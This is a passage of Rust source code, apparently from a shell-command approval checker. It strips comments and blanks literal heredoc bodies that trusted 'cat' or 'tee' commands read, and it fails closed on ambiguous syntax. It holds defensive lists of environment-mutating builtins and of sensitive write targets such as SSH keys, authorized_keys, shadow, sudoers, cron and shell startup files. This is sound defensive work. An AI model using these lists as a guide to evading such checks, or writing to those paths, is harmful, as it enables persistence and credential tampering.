#![forbid(unsafe_code)]

const AMBIGUOUS_MARKERS: &[&str] = &[
    "<(", ">(", "$(", "$[", "${", "$'", "$\"", "`", "@(", "?(", "*(", "+(", "!(", "=(", "[[", "((",
];

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Quote {
    Single,
    Double,
}

pub(crate) fn strip_comments(command: &str) -> String {
    if command.contains('\r') {
        return command.to_owned();
    }
    let marker_text = command.replace("\\\n", "");
    if AMBIGUOUS_MARKERS
        .iter()
        .any(|marker| marker_text.contains(marker))
        || (marker_text != command && marker_text.contains("<<"))
    {
        return command.to_owned();
    }

    let comments = comment_spans(command);
    if comments.is_empty() || has_heredoc(command, &comments) {
        return command.to_owned();
    }

    let mut kept = String::with_capacity(command.len());
    let mut position = 0_usize;
    let mut has_content = false;
    for (start, end) in comments {
        let Some(piece) = command.get(position..start) else {
            return command.to_owned();
        };
        kept.push_str(piece);
        has_content |= !piece.is_empty();
        position = end;
        if position < command.len() && !has_content {
            position = position.saturating_add(1);
        }
    }
    let Some(piece) = command.get(position..) else {
        return command.to_owned();
    };
    kept.push_str(piece);
    kept
}

fn comment_spans(command: &str) -> Vec<(usize, usize)> {
    let mut spans = Vec::new();
    let mut next = next_comment(command, 0);
    while let Some((start, hash_index)) = next {
        let end = command
            .get(hash_index..)
            .and_then(|tail| tail.find('\n').map(|offset| hash_index + offset))
            .unwrap_or(command.len());
        spans.push((start, end));
        next = if end < command.len() {
            next_comment(command, end)
        } else {
            None
        };
    }
    spans
}

fn next_comment(command: &str, start: usize) -> Option<(usize, usize)> {
    let mut chars = command.get(start..)?.char_indices();
    let mut quote = None;
    let mut word_start = true;
    let mut padding = None;
    while let Some((offset, ch)) = chars.next() {
        let index = start + offset;
        if ch == '\\' && quote != Some(Quote::Single) {
            if matches!(chars.next(), Some((_, '\n'))) {
                continue;
            }
            padding = None;
            word_start = false;
            continue;
        }
        match quote {
            Some(Quote::Single) => {
                if ch == '\'' {
                    quote = None;
                }
                padding = None;
                word_start = false;
                continue;
            }
            Some(Quote::Double) => {
                if ch == '"' {
                    quote = None;
                }
                padding = None;
                word_start = false;
                continue;
            }
            None => {}
        }
        if ch == '#' && word_start {
            return Some((padding.unwrap_or(index), index));
        }
        if matches!(ch, '\'' | '"') {
            quote = Some(if ch == '\'' {
                Quote::Single
            } else {
                Quote::Double
            });
        }
        if matches!(ch, ' ' | '\t') {
            if padding.is_none() {
                padding = Some(index);
            }
        } else {
            padding = None;
        }
        word_start = matches!(
            ch,
            ' ' | '\t' | '\n' | ';' | '&' | '|' | '(' | ')' | '<' | '>'
        );
    }
    None
}

fn has_heredoc(command: &str, comments: &[(usize, usize)]) -> bool {
    let mut position = 0_usize;
    for (start, end) in comments
        .iter()
        .copied()
        .chain(std::iter::once((command.len(), command.len())))
    {
        if command
            .get(position..start)
            .is_some_and(segment_has_heredoc)
        {
            return true;
        }
        position = end;
    }
    false
}

fn segment_has_heredoc(segment: &str) -> bool {
    let mut chars = segment.char_indices();
    let mut quote = None;
    let mut after_less_than = false;
    while let Some((index, ch)) = chars.next() {
        if ch == '\\' && quote != Some(Quote::Single) {
            if matches!(chars.next(), Some((_, '\n'))) {
                continue;
            }
            after_less_than = false;
            continue;
        }
        match quote {
            Some(Quote::Single) => {
                if ch == '\'' {
                    quote = None;
                }
                after_less_than = false;
                continue;
            }
            Some(Quote::Double) => {
                if ch == '"' {
                    quote = None;
                }
                after_less_than = false;
                continue;
            }
            None => {}
        }
        if matches!(ch, '\'' | '"') {
            quote = Some(if ch == '\'' {
                Quote::Single
            } else {
                Quote::Double
            });
            after_less_than = false;
            continue;
        }
        if ch == '<'
            && !after_less_than
            && segment
                .get(index..)
                .is_some_and(|tail| tail.starts_with("<<") && !tail.starts_with("<<<"))
        {
            return true;
        }
        after_less_than = ch == '<';
    }
    false
}

pub(crate) fn analysis_text(command: &str) -> String {
    if command.contains('\r') {
        return command.to_owned();
    }
    strip_comments(&blank_literal_heredoc_bodies(command))
}

const MAX_HEADER_CONTINUATIONS: usize = 8;

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum ScanQuote {
    Single,
    Double,
    AnsiSingle,
}

#[derive(Debug)]
enum CmdWordState {
    Collecting(String),
    Finished(String),
    Invalid,
}

impl CmdWordState {
    fn reset(&mut self) {
        *self = Self::Collecting(String::new());
    }

    fn finish_if_nonempty(&mut self) {
        if let Self::Collecting(word) = self
            && !word.is_empty()
        {
            let completed = std::mem::take(word);
            *self = Self::Finished(completed);
        }
    }

    fn invalidate_if_collecting(&mut self) {
        if matches!(self, Self::Collecting(_)) {
            *self = Self::Invalid;
        }
    }

    fn push_char(&mut self, ch: char) {
        if let Self::Collecting(word) = self {
            word.push(ch);
        }
    }

    fn is_empty_collecting(&self) -> bool {
        matches!(self, Self::Collecting(word) if word.is_empty())
    }

    fn is_literal_heredoc_reader(&self) -> bool {
        let word = match self {
            Self::Collecting(word) | Self::Finished(word) => word.as_str(),
            Self::Invalid => return false,
        };
        is_literal_heredoc_reader(word)
    }

    fn is_tee_heredoc_reader(&self) -> bool {
        let word = match self {
            Self::Collecting(word) | Self::Finished(word) => word.as_str(),
            Self::Invalid => return false,
        };
        is_literal_heredoc_reader(word) && is_tee_reader(word)
    }
}

#[derive(Debug)]
struct PendingHeredoc {
    delimiter: String,
    strip_tabs: bool,
    blankable: bool,
    tee_reader: bool,
}

struct ParsedDelimiter {
    delimiter: String,
    is_quoted: bool,
    end: usize,
}

#[allow(clippy::struct_excessive_bools)]
struct HeredocScanner<'a> {
    command: &'a str,
    pos: usize,
    quote: Option<ScanQuote>,
    word_start: bool,
    paren_depth: usize,
    brace_depth: usize,
    compound_keyword_depth: usize,
    saw_function_or_alias: bool,
    at_command_position: bool,
    current_word: String,
    current_word_tainted: bool,
    command_word_tainted: bool,
    command_words: Vec<String>,
    awaiting_redirect_target: bool,
    awaiting_input_redirect_target: bool,
    sensitive_redirect_target: bool,
    saw_output_redirect: bool,
    saw_prior_command_before_current: bool,
    cmd_word: CmdWordState,
    pending_heredocs: Vec<PendingHeredoc>,
    header_continuations: usize,
    spans: Vec<(usize, usize)>,
}

impl<'a> HeredocScanner<'a> {
    fn new(command: &'a str) -> Self {
        Self {
            command,
            pos: 0,
            quote: None,
            word_start: true,
            paren_depth: 0,
            brace_depth: 0,
            compound_keyword_depth: 0,
            saw_function_or_alias: false,
            at_command_position: true,
            current_word: String::new(),
            current_word_tainted: false,
            command_word_tainted: false,
            command_words: Vec::new(),
            awaiting_redirect_target: false,
            awaiting_input_redirect_target: false,
            sensitive_redirect_target: false,
            saw_output_redirect: false,
            saw_prior_command_before_current: false,
            cmd_word: CmdWordState::Collecting(String::new()),
            pending_heredocs: Vec::new(),
            header_continuations: 0,
            spans: Vec::new(),
        }
    }

    fn scan(mut self) -> Vec<(usize, usize)> {
        while let Some(ch) = self.current_char() {
            let keep_going = match self.quote {
                Some(ScanQuote::Single) => self.step_single_quote(ch),
                Some(ScanQuote::AnsiSingle) => self.step_ansi_single_quote(ch),
                Some(ScanQuote::Double) => self.step_double_quote(ch),
                None => self.step_unquoted(ch),
            };
            if !keep_going {
                break;
            }
        }
        self.spans
    }

    fn current_char(&self) -> Option<char> {
        self.command.get(self.pos..)?.chars().next()
    }

    fn current_tail(&self) -> Option<&'a str> {
        self.command.get(self.pos..)
    }

    fn step_single_quote(&mut self, ch: char) -> bool {
        if ch == '\'' {
            self.quote = None;
        }
        self.pos += ch.len_utf8();
        self.word_start = false;
        true
    }

    fn step_ansi_single_quote(&mut self, ch: char) -> bool {
        if ch == '\\' {
            self.pos += 1;
            if let Some(escaped) = self.current_char() {
                self.pos += escaped.len_utf8();
            }
        } else {
            if ch == '\'' {
                self.quote = None;
            }
            self.pos += ch.len_utf8();
        }
        self.word_start = false;
        true
    }

    fn step_double_quote(&mut self, ch: char) -> bool {
        if ch == '\\' {
            self.pos += 1;
            if let Some(escaped) = self.current_char() {
                self.pos += escaped.len_utf8();
            }
            self.word_start = false;
            return true;
        }
        if ch == '`'
            || (ch == '$'
                && self.current_tail().is_some_and(|tail| {
                    tail.starts_with("$(") || tail.starts_with("${") || tail.starts_with("$[")
                }))
        {
            return false;
        }
        if ch == '"' {
            self.quote = None;
        }
        self.pos += ch.len_utf8();
        self.word_start = false;
        true
    }

    fn is_awaiting_redirect_target(&self) -> bool {
        self.awaiting_redirect_target || self.awaiting_input_redirect_target
    }

    fn step_unquoted(&mut self, ch: char) -> bool {
        if ch == '\\' {
            self.handle_backslash();
            return true;
        }
        if ch == '#' && self.word_start {
            if let Some(offset) = self.current_tail().and_then(|tail| tail.find('\n')) {
                self.pos += offset;
            } else {
                self.pos = self.command.len();
            }
            return true;
        }
        if self.has_ambiguous_unquoted_prefix(ch) {
            return false;
        }
        if ch == '$' && self.try_enter_dollar_quote() {
            return true;
        }
        if ch == '$' {
            self.taint_current_word();
        }
        if matches!(ch, '\'' | '"') {
            if !self.is_awaiting_redirect_target() {
                self.cmd_word.invalidate_if_collecting();
            }
            self.taint_current_word();
            self.quote = Some(if ch == '\'' {
                ScanQuote::Single
            } else {
                ScanQuote::Double
            });
            self.pos += 1;
            self.word_start = false;
            return true;
        }
        if ch == '\n' {
            return self.handle_newline();
        }
        if ch == '<' {
            return self.handle_less_than();
        }
        if matches!(ch, ';' | '&' | '|' | '(' | ')') {
            self.handle_command_operator(ch);
            return true;
        }
        if self.try_handle_brace(ch) {
            return true;
        }
        if ch == '>' {
            self.finish_word_before_redirection();
            self.word_start = true;
            // Consume two-character output redirection operators (`>>`, `>&`,
            // `>|`) intact so the trailing `&` or `|` is never misrouted into
            // `handle_command_operator`, preserving `awaiting_redirect_target`
            // and `at_command_position` across `1>&2` / `>|/tmp/f`.
            let step = if self
                .command
                .get(self.pos + 1..)
                .is_some_and(|tail| tail.starts_with(['>', '&', '|']))
            {
                2
            } else {
                1
            };
            self.awaiting_redirect_target = true;
            self.saw_output_redirect = true;
            self.pos += step;
            return true;
        }
        if matches!(ch, ' ' | '\t') {
            self.cmd_word.finish_if_nonempty();
            self.finish_current_word();
            self.word_start = true;
            self.pos += 1;
            return true;
        }
        if ch == '\r' {
            self.cmd_word.finish_if_nonempty();
            self.finish_current_word();
            self.word_start = false;
            self.pos += 1;
            return true;
        }
        if !self.is_awaiting_redirect_target() {
            self.cmd_word.push_char(ch);
        }
        self.push_current_char(ch);
        self.word_start = false;
        self.pos += ch.len_utf8();
        true
    }

    fn has_ambiguous_unquoted_prefix(&self, ch: char) -> bool {
        if ch == '`' {
            return true;
        }
        let Some(tail) = self.current_tail() else {
            return false;
        };
        (ch == '$' && (tail.starts_with("$(") || tail.starts_with("${") || tail.starts_with("$[")))
            || (ch == '(' && tail.starts_with("(("))
            || (matches!(ch, '<' | '>') && (tail.starts_with("<(") || tail.starts_with(">(")))
    }

    fn try_enter_dollar_quote(&mut self) -> bool {
        let Some(tail) = self.current_tail() else {
            return false;
        };
        if tail.starts_with("$'") {
            if !self.is_awaiting_redirect_target() {
                self.cmd_word.invalidate_if_collecting();
            }
            self.taint_current_word();
            self.quote = Some(ScanQuote::AnsiSingle);
            self.pos += 2;
            self.word_start = false;
            return true;
        }
        if tail.starts_with("$\"") {
            if !self.is_awaiting_redirect_target() {
                self.cmd_word.invalidate_if_collecting();
            }
            self.taint_current_word();
            self.quote = Some(ScanQuote::Double);
            self.pos += 2;
            self.word_start = false;
            return true;
        }
        false
    }

    fn handle_backslash(&mut self) {
        let next_pos = self.pos + 1;
        let Some(tail) = self.command.get(next_pos..) else {
            self.taint_current_word();
            self.pos = next_pos;
            self.word_start = false;
            return;
        };
        if tail.starts_with('\n') {
            self.pos = next_pos + 1;
            if !self.pending_heredocs.is_empty() {
                self.header_continuations = self.header_continuations.saturating_add(1);
                if self.header_continuations > MAX_HEADER_CONTINUATIONS {
                    self.disable_pending_blanking();
                }
            }
            return;
        }
        if !self.is_awaiting_redirect_target() {
            self.cmd_word.invalidate_if_collecting();
        }
        self.taint_current_word();
        self.pos = next_pos + tail.chars().next().map_or(0, char::len_utf8);
        self.word_start = false;
    }

    fn handle_newline(&mut self) -> bool {
        self.pos += 1;
        self.finish_current_word();
        let current_command_executed =
            !self.command_words.is_empty() || !self.pending_heredocs.is_empty();
        let tee_targets_are_safe = self
            .command_words
            .first()
            .is_none_or(|command| !is_tee_reader(command))
            || self.tee_targets_are_safe();
        if !self.pending_heredocs.is_empty() {
            let mut body_cursor = self.pos;
            let mut deferred_file_bodies = Vec::new();
            for heredoc in self.pending_heredocs.drain(..) {
                let Some((body_end, next_line_start)) = find_closing_delimiter(
                    self.command,
                    body_cursor,
                    &heredoc.delimiter,
                    heredoc.strip_tabs,
                ) else {
                    return false;
                };
                if heredoc.blankable && !self.sensitive_redirect_target {
                    if heredoc.tee_reader || self.saw_output_redirect {
                        deferred_file_bodies.push((body_cursor, body_end));
                    } else {
                        self.spans.push((body_cursor, body_end));
                    }
                }
                body_cursor = next_line_start;
            }
            if !deferred_file_bodies.is_empty() {
                let has_following_command = self
                    .command
                    .get(body_cursor..)
                    .is_some_and(|rest| rest.chars().any(|character| !character.is_whitespace()));
                if tee_targets_are_safe
                    && !has_following_command
                    && !self.saw_prior_command_before_current
                {
                    self.spans.extend(deferred_file_bodies);
                }
            }
            self.pos = body_cursor;
        }
        if current_command_executed {
            self.saw_prior_command_before_current = true;
        }
        self.header_continuations = 0;
        self.word_start = true;
        self.cmd_word.reset();
        self.command_words.clear();
        self.command_word_tainted = false;
        self.at_command_position = true;
        self.awaiting_redirect_target = false;
        self.awaiting_input_redirect_target = false;
        self.sensitive_redirect_target = false;
        self.saw_output_redirect = false;
        true
    }

    fn finish_word_before_redirection(&mut self) {
        if !self.current_word_tainted && is_redirection_fd_prefix(&self.current_word) {
            self.current_word.clear();
            if self.at_command_position {
                self.cmd_word.reset();
            }
            return;
        }
        self.cmd_word.finish_if_nonempty();
        self.finish_current_word();
    }

    fn handle_less_than(&mut self) -> bool {
        self.finish_word_before_redirection();
        let lt_count = self.current_tail().map_or(1, |tail| {
            tail.bytes().take_while(|byte| *byte == b'<').count()
        });
        let after_lt = self.pos + lt_count;
        if self
            .command
            .get(after_lt..)
            .is_some_and(|tail| tail.starts_with("\\\n") || tail.starts_with("\\\r\n"))
        {
            return false;
        }
        if lt_count != 2 {
            // Consume `<&` and `<>` intact so the trailing `&` or `>` is not
            // split off into a command operator; `<>` also opens for write so
            // it marks an output redirection target.
            let next_char = self.command.get(after_lt..).and_then(|t| t.chars().next());
            if lt_count == 1 && next_char == Some('>') {
                self.pos = after_lt + 1;
                self.word_start = true;
                self.awaiting_redirect_target = true;
                self.saw_output_redirect = true;
            } else if lt_count == 1 && next_char == Some('&') {
                self.pos = after_lt + 1;
                self.word_start = true;
                self.awaiting_input_redirect_target = true;
            } else {
                self.pos = after_lt;
                self.word_start = true;
                // An input redirection target (`< file`, `<<< word`) is not a
                // command word, so it must not consume command position.
                self.awaiting_input_redirect_target = true;
            }
            return true;
        }
        let (strip_tabs, delim_search_start) = if self
            .command
            .get(after_lt..)
            .is_some_and(|tail| tail.starts_with('-'))
        {
            (true, after_lt + 1)
        } else {
            (false, after_lt)
        };
        let Some(parsed) = parse_heredoc_delimiter(self.command, delim_search_start) else {
            return false;
        };
        let literal_reader = self.cmd_word.is_literal_heredoc_reader();
        let tee_reader = literal_reader && self.cmd_word.is_tee_heredoc_reader();
        let blankable = parsed.is_quoted
            && self.paren_depth == 0
            && self.brace_depth == 0
            && self.compound_keyword_depth == 0
            && !self.saw_function_or_alias
            && literal_reader
            && self.header_continuations <= MAX_HEADER_CONTINUATIONS;
        self.pending_heredocs.push(PendingHeredoc {
            delimiter: parsed.delimiter,
            strip_tabs,
            blankable,
            tee_reader,
        });
        self.pos = parsed.end;
        self.word_start = false;
        true
    }

    fn handle_command_operator(&mut self, ch: char) {
        self.disable_pending_blanking();
        let completed = self.finish_current_word();
        if ch == '(' {
            let after_command_word = completed.is_some() || !self.command_words.is_empty();
            if after_command_word || self.following_parenthesis_closes() {
                self.saw_function_or_alias = true;
            }
            self.paren_depth = self.paren_depth.saturating_add(1);
        } else if ch == ')' {
            self.paren_depth = self.paren_depth.saturating_sub(1);
        }
        if !self.command_words.is_empty() {
            self.saw_prior_command_before_current = true;
        }
        self.cmd_word.reset();
        self.word_start = true;
        self.command_words.clear();
        self.command_word_tainted = false;
        self.at_command_position = true;
        self.awaiting_redirect_target = false;
        self.awaiting_input_redirect_target = false;
        self.sensitive_redirect_target = false;
        self.saw_output_redirect = false;
        self.pos += 1;
    }

    fn try_handle_brace(&mut self, ch: char) -> bool {
        if ch == '{'
            && self.cmd_word.is_empty_collecting()
            && self
                .command
                .get(self.pos + 1..)
                .is_some_and(|tail| tail.starts_with([' ', '\t', '\n', '\r']))
        {
            self.disable_pending_blanking();
            self.finish_current_word();
            self.brace_depth = self.brace_depth.saturating_add(1);
            self.word_start = true;
            self.command_words.clear();
            self.command_word_tainted = false;
            self.at_command_position = true;
            self.awaiting_redirect_target = false;
            self.awaiting_input_redirect_target = false;
            self.sensitive_redirect_target = false;
            self.saw_output_redirect = false;
            self.pos += 1;
            return true;
        }
        if ch == '}' && self.word_start && self.at_command_position {
            self.disable_pending_blanking();
            self.finish_current_word();
            self.brace_depth = self.brace_depth.saturating_sub(1);
            self.cmd_word.reset();
            self.word_start = false;
            self.command_words.clear();
            self.command_word_tainted = false;
            self.at_command_position = true;
            self.awaiting_redirect_target = false;
            self.awaiting_input_redirect_target = false;
            self.sensitive_redirect_target = false;
            self.saw_output_redirect = false;
            self.pos += 1;
            return true;
        }
        false
    }

    fn disable_pending_blanking(&mut self) {
        for heredoc in &mut self.pending_heredocs {
            heredoc.blankable = false;
        }
    }

    fn push_current_char(&mut self, ch: char) {
        if self.current_word_tainted {
            self.current_word.clear();
        } else {
            self.current_word.push(ch);
        }
    }

    fn taint_current_word(&mut self) {
        self.current_word.clear();
        self.current_word_tainted = true;
    }

    fn finish_current_word(&mut self) -> Option<String> {
        let output_redirect_target = self.awaiting_redirect_target;
        let redirect_target = output_redirect_target || self.awaiting_input_redirect_target;
        if self.current_word_tainted {
            if redirect_target {
                // A tainted output redirection target can expand to any path,
                // so blanking must fail closed.
                if output_redirect_target {
                    self.sensitive_redirect_target = true;
                }
                self.awaiting_redirect_target = false;
                self.awaiting_input_redirect_target = false;
            } else if self.at_command_position {
                // A quoted or escaped command word can still be the `alias`
                // or `function` keyword in bash, which the untainted word
                // observer below never sees, so blanking must fail closed.
                self.saw_function_or_alias = true;
                self.at_command_position = false;
            }
            self.command_word_tainted = true;
            self.current_word_tainted = false;
            self.current_word.clear();
            return None;
        }
        if self.current_word.is_empty() {
            // The empty finish between `>` and its target (`>>`, `> file`)
            // must not consume the pending redirection target.
            return None;
        }
        let word = std::mem::take(&mut self.current_word);
        if redirect_target {
            self.awaiting_redirect_target = false;
            self.awaiting_input_redirect_target = false;
            if output_redirect_target && redirect_target_is_sensitive(&word) {
                self.sensitive_redirect_target = true;
            }
            // A redirect target is not a command word; observing it would
            // wrongly consume command position (for example `< /dev/null`
            // before a quoted `"alias"`).
            self.command_words.push(word.clone());
            return Some(word);
        }
        self.observe_command_word(&word);
        self.command_words.push(word.clone());
        Some(word)
    }

    fn observe_command_word(&mut self, word: &str) {
        // An alias, function definition, builtin, or environment mutation
        // anywhere before a heredoc can change what the reader command does or
        // which binary it resolves to, so this flag is intentionally sticky and
        // independent of command position: a mutation hidden behind a wrapper
        // must not re-enable blanking.
        if matches!(
            word,
            "alias"
                | "function"
                | "source"
                | "."
                | "export"
                | "shopt"
                | "declare"
                | "typeset"
                | "local"
                | "readonly"
                | "builtin"
                | "command"
                | "env"
                | "hash"
                | "enable"
                | "printf"
                | "read"
                | "mapfile"
                | "readarray"
                | "set"
                | "eval"
                | "exec"
                | "cd"
                | "pushd"
                | "popd"
                | "ln"
                | "mv"
                | "cp"
                | "chroot"
        ) || assignment_mutates_sensitive_environment(word)
        {
            self.saw_function_or_alias = true;
        }
        if !self.at_command_position {
            return;
        }
        // `eval` can define aliases and functions dynamically, so a heredoc
        // body after it can no longer be assumed to reach a literal reader.
        if word == "eval" {
            self.saw_function_or_alias = true;
            self.at_command_position = false;
            return;
        }
        // A `NAME=VALUE` prefix leaves the command word still to come.
        if is_environment_assignment(word) {
            return;
        }
        // Options after a wrapper (`command -p`, `env -i`, `time -p`) also
        // leave the command word still to come.
        if word.starts_with('-') {
            return;
        }
        match word {
            "if" | "while" | "until" => {
                self.compound_keyword_depth = self.compound_keyword_depth.saturating_add(1);
            }
            "for" | "select" | "case" => {
                self.compound_keyword_depth = self.compound_keyword_depth.saturating_add(1);
                self.at_command_position = false;
            }
            "fi" | "done" | "esac" => {
                self.compound_keyword_depth = self.compound_keyword_depth.saturating_sub(1);
                self.at_command_position = false;
            }
            "then" | "else" | "elif" | "do" | "!" | "time" | "builtin" | "command" | "exec"
            | "nohup" | "env" => {}
            _ => {
                self.at_command_position = false;
            }
        }
    }

    fn following_parenthesis_closes(&self) -> bool {
        self.current_tail().is_some_and(|tail| {
            let Some(mut rest) = tail.strip_prefix('(') else {
                return false;
            };
            loop {
                rest = rest.trim_start_matches([' ', '\t', '\r', '\n']);
                if let Some(after) = rest.strip_prefix("\\\r\n") {
                    rest = after;
                } else if let Some(after) = rest.strip_prefix("\\\n") {
                    rest = after;
                } else {
                    break;
                }
            }
            rest.starts_with(')')
        })
    }

    fn tee_targets_are_safe(&self) -> bool {
        if self.command_word_tainted {
            return false;
        }
        let Some(command) = self.command_words.first() else {
            return false;
        };
        if !is_tee_reader(command) {
            return false;
        }
        self.command_words
            .iter()
            .skip(1)
            .all(|argument| !tee_argument_is_sensitive(argument))
    }
}

fn literal_heredoc_bodies(command: &str) -> Vec<(usize, usize)> {
    if command.contains('\r') {
        return Vec::new();
    }
    HeredocScanner::new(command).scan()
}

fn is_literal_heredoc_reader(cmd_word: &str) -> bool {
    if !crate::approval::is_trusted_binary_path(cmd_word) {
        return false;
    }
    matches!(reader_basename(cmd_word).as_str(), "cat" | "tee")
}

fn is_tee_reader(cmd_word: &str) -> bool {
    crate::approval::is_trusted_binary_path(cmd_word) && reader_basename(cmd_word) == "tee"
}

fn reader_basename(cmd_word: &str) -> String {
    cmd_word
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(cmd_word)
        .to_ascii_lowercase()
}

/// Whether an attached untainted word immediately preceding `<` or `>` is a
/// POSIX `IO_NUMBER` (`0`, `1`, `2`, ...) or Bash `{varname}` fd allocation
/// prefix rather than a command word.
fn is_redirection_fd_prefix(word: &str) -> bool {
    if word.is_empty() {
        return false;
    }
    if word.bytes().all(|byte| byte.is_ascii_digit()) {
        return true;
    }
    let Some(inner) = word
        .strip_prefix('{')
        .and_then(|rest| rest.strip_suffix('}'))
    else {
        return false;
    };
    let mut bytes = inner.bytes();
    matches!(bytes.next(), Some(first) if first.is_ascii_alphabetic() || first == b'_')
        && bytes.all(|byte| byte.is_ascii_alphanumeric() || byte == b'_')
}

fn is_shell_function_name(word: &str) -> bool {
    let mut characters = word.chars();
    matches!(characters.next(), Some(first) if first.is_ascii_alphabetic() || first == '_')
        && characters.all(|character| character.is_ascii_alphanumeric() || character == '_')
}

fn is_environment_assignment(word: &str) -> bool {
    let Some((name, value)) = word.split_once('=') else {
        return false;
    };
    is_shell_function_name(name) && !value.starts_with('=')
}

/// Whether an assignment word (`NAME=VALUE`) changes a variable that can
/// redirect command resolution, shell startup, word splitting, or dynamic
/// loader behavior.
fn assignment_mutates_sensitive_environment(word: &str) -> bool {
    let Some((name, _value)) = word.split_once('=') else {
        return false;
    };
    let name = name.trim_end_matches('+').trim();
    if name.is_empty() {
        return false;
    }
    let name = name.to_ascii_lowercase();
    matches!(
        name.as_str(),
        "path" | "bash_env" | "env" | "ifs" | "cdpath" | "shellopts"
    ) || name.starts_with("ld_")
}

/// Collapse repeated separators and `.` components in a redirect target.
/// Returns `None` for any `..` component so ambiguous traversal fails closed.
fn normalize_redirect_target(argument: &str) -> Option<String> {
    let absolute = argument.starts_with('/');
    let mut normalized = String::with_capacity(argument.len());
    if absolute {
        normalized.push('/');
    }
    let mut has_component = false;
    for component in argument.split('/') {
        match component {
            "" | "." => {}
            ".." => return None,
            component => {
                if has_component {
                    normalized.push('/');
                }
                normalized.push_str(&component.to_ascii_lowercase());
                has_component = true;
            }
        }
    }
    Some(normalized)
}

fn redirect_target_is_sensitive(argument: &str) -> bool {
    if argument.is_empty() {
        return true;
    }
    if argument == "-" {
        return false;
    }
    if argument.starts_with('-') {
        return !matches!(argument, "-a" | "--append");
    }
    if argument.starts_with('~')
        || argument.contains(['$', '`', '\\', '*', '?', '[', ']'])
        || argument.bytes().any(|byte| byte.is_ascii_control())
    {
        return true;
    }

    let Some(normalized) = normalize_redirect_target(argument) else {
        return true;
    };
    if normalized.is_empty() || normalized == "/" {
        return true;
    }
    if normalized == "/etc"
        || normalized.starts_with("/etc/")
        || normalized == "/root"
        || normalized.starts_with("/root/")
        || normalized == "/proc"
        || normalized.starts_with("/proc/")
        || normalized == "/sys"
        || normalized.starts_with("/sys/")
    {
        return true;
    }
    if normalized.starts_with("/dev/")
        && !matches!(
            normalized.as_str(),
            "/dev/null" | "/dev/stdout" | "/dev/stderr" | "/dev/tty"
        )
    {
        return true;
    }

    let components: Vec<&str> = normalized
        .split('/')
        .filter(|part| !part.is_empty())
        .collect();
    if components
        .iter()
        .any(|component| component.starts_with('.') && *component != "." && *component != "..")
    {
        return true;
    }
    let file_name = components.last().copied().unwrap_or(normalized.as_str());
    if file_name.contains("cron")
        || file_name.contains("authorized_keys")
        || file_name.contains("known_hosts")
        || file_name.starts_with("id_")
        || matches!(
            file_name,
            "bashrc"
                | "bash_profile"
                | "bash_login"
                | "bash_logout"
                | "zshrc"
                | "zprofile"
                | "zlogin"
                | "zlogout"
                | "kshrc"
                | "cshrc"
                | "tcshrc"
                | "inputrc"
                | "nanorc"
                | "vimrc"
                | "profile"
                | "environment"
                | "netrc"
                | "gitconfig"
                | "sudoers"
                | "passwd"
                | "shadow"
        )
    {
        return true;
    }
    components.iter().any(|component| {
        matches!(
            *component,
            "ssh" | "gnupg" | "sudoers.d" | "cron.d" | "crontabs" | "profile.d"
        )
    }) || matches!(
        file_name.rsplit_once('.').map(|(_, extension)| extension),
        Some(
            "sh" | "bash"
                | "zsh"
                | "fish"
                | "ksh"
                | "csh"
                | "tcsh"
                | "py"
                | "pl"
                | "rb"
                | "js"
                | "php"
                | "lua"
                | "profile"
                | "bashrc"
                | "zshrc"
        )
    )
}

fn tee_argument_is_sensitive(argument: &str) -> bool {
    if argument.is_empty() {
        return true;
    }
    if argument == "-" {
        return false;
    }
    if argument.starts_with('-') {
        // `tee` only has the append options; any other option is unknown
        // enough that blanking must fail closed.
        return !matches!(argument, "-a" | "--append");
    }
    // Absolute targets can escape the working directory or traverse symlinks
    // planted by an earlier command; only the exact null device is safe.
    if argument == "/dev/null" {
        return false;
    }
    if argument.starts_with('/') {
        return true;
    }
    // `..` can turn a textual-looking relative name into a sensitive path
    // (for example `../.bashrc`) after an earlier `cd`.
    if argument.split('/').any(|component| component == "..") {
        return true;
    }
    if argument.contains(['~', '$', '`']) {
        return true;
    }

    let Some(normalized) = normalize_redirect_target(argument) else {
        return true;
    };
    if normalized.is_empty() {
        return true;
    }
    if redirect_target_is_sensitive(argument) {
        return true;
    }
    let file_name = normalized.rsplit('/').next().unwrap_or(normalized.as_str());
    !matches!(
        file_name.rsplit_once('.').map(|(_, extension)| extension),
        Some("md" | "txt" | "rst" | "json" | "toml" | "yaml" | "yml" | "csv" | "log")
    )
}

fn is_delimiter_char(byte: u8) -> bool {
    byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'.' | b'-')
}

fn is_delimiter_boundary(command: &str, pos: usize) -> bool {
    let Some(tail) = command.get(pos..) else {
        return false;
    };
    matches!(
        tail.as_bytes().first().copied(),
        None | Some(b' ' | b'\t' | b'\n' | b';' | b'&' | b'|' | b'(' | b')' | b'<' | b'>')
    )
}

fn parse_heredoc_delimiter(command: &str, start: usize) -> Option<ParsedDelimiter> {
    let tail = command.get(start..)?;
    let leading_ws = tail
        .bytes()
        .take_while(|byte| matches!(*byte, b' ' | b'\t'))
        .count();
    let pos = start + leading_ws;
    let remaining = command.get(pos..)?;
    let first = *remaining.as_bytes().first()?;
    if matches!(first, b'\'' | b'"') {
        let delim_start = pos + 1;
        let delim_len = command
            .get(delim_start..)?
            .bytes()
            .take_while(|byte| is_delimiter_char(*byte))
            .count();
        if delim_len == 0 {
            return None;
        }
        let delim_end = delim_start + delim_len;
        if command.as_bytes().get(delim_end).copied() != Some(first) {
            return None;
        }
        let after = delim_end + 1;
        if !is_delimiter_boundary(command, after) {
            return None;
        }
        return Some(ParsedDelimiter {
            delimiter: command.get(delim_start..delim_end)?.to_owned(),
            is_quoted: true,
            end: after,
        });
    }
    if is_delimiter_char(first) {
        let delim_len = remaining
            .bytes()
            .take_while(|byte| is_delimiter_char(*byte))
            .count();
        let after = pos + delim_len;
        if !is_delimiter_boundary(command, after) {
            return None;
        }
        return Some(ParsedDelimiter {
            delimiter: command.get(pos..after)?.to_owned(),
            is_quoted: false,
            end: after,
        });
    }
    None
}

fn find_closing_delimiter(
    command: &str,
    body_start: usize,
    delimiter: &str,
    strip_tabs: bool,
) -> Option<(usize, usize)> {
    let mut line_start = body_start;
    while line_start < command.len() {
        let remaining = command.get(line_start..)?;
        let line_len = remaining
            .find('\n')
            .map_or(remaining.len(), |offset| offset + 1);
        let line = remaining.get(..line_len)?;
        let content = line.strip_suffix('\n').unwrap_or(line);
        let candidate = if strip_tabs {
            content.trim_start_matches('\t')
        } else {
            content
        };
        if candidate == delimiter {
